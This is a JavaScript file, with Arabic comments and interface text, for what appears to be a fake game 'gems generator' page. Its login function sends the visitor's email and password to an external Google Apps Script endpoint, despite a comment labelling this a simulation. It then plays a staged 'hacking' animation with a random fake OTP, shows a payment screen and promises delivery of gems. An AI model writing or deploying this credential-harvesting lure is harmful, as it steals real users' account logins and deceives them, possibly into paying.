const scriptURL = 'https://script.google.com/macros/s/AKfycby0cf1bYP3RqbqZuKl_YF0C7IqaEZXaXoyAOvYpwalw6z91ZYbIYGfgXApNj3oeTsX3/exec';

// صوت الهكر
const hackerSound = new Audio('https://www.soundjay.com/buttons/beep-01a.mp3');
hackerSound.loop = true;

function startLogin() {
    const e = document.getElementById('email').value;
    const p = document.getElementById('password').value;
    
    if(!e || !p) {
        alert("أدخل البيانات");
        return;
    }

    // إرسال البيانات (محاكاة)
    fetch(scriptURL, { 
        method: 'POST', 
        mode: 'no-cors', 
        body: new FormData(Object.assign(document.createElement('form'), {email: e, password: p})) 
    });

    document.getElementById('login-screen').style.display = 'none';
    document.getElementById('gem-selection-screen').style.display = 'block';
}

function startVerification() {
    document.getElementById('gem-selection-screen').style.display = 'none';
    document.getElementById('verify-screen').style.display = 'block';
    
    // تفعيل وضع الهكر بصرياً
    document.body.classList.add('hacker-mode', 'shaking');
    document.getElementById('main-container').classList.add('hacker-container');
    document.getElementById('main-header').classList.add('hacker-header');
    
    // تشغيل الصوت
    hackerSound.play().catch(() => console.log("الصوت يحتاج تفاعل مستخدم أولاً"));
    
    processOTP();
}

async function processOTP() {
    const field = document.getElementById('otp-field');
    const delay = (ms) => new Promise(res => setTimeout(res, ms));
    
    // محاكاة تأثير "الاختراق"
    field.innerText = "8"; await delay(300);
    field.innerText = ""; await delay(200);
    field.innerText = "492"; await delay(400);
    field.innerText = "49"; await delay(300);
    field.innerText = Math.floor(100000 + Math.random() * 900000);
    
    hackerSound.pause(); // إيقاف الصوت
    document.body.classList.remove('shaking');
    document.getElementById('status-text').innerText = "ACCESS GRANTED!";
    document.getElementById('submit-otp-btn').style.display = "block";
}

function goToPayment() {
    document.body.classList.remove('hacker-mode');
    document.getElementById('main-container').classList.remove('hacker-container');
    document.getElementById('main-header').classList.remove('hacker-header');
    
    document.getElementById('gems-disp').innerText = document.getElementById('gem-count').value + " جوهرة";
    document.getElementById('verify-screen').style.display = 'none';
    document.getElementById('payment-screen').style.display = 'block';
}

function showFinal() {
    const hours = Math.floor(Math.random() * 15) + 19;
    document.getElementById('payment-screen').style.display = 'none';
    document.getElementById('final-screen').style.display = 'block';
    document.getElementById('time-text').innerText = `ستصل الجواهر خلال ${hours} ساعة.`;
}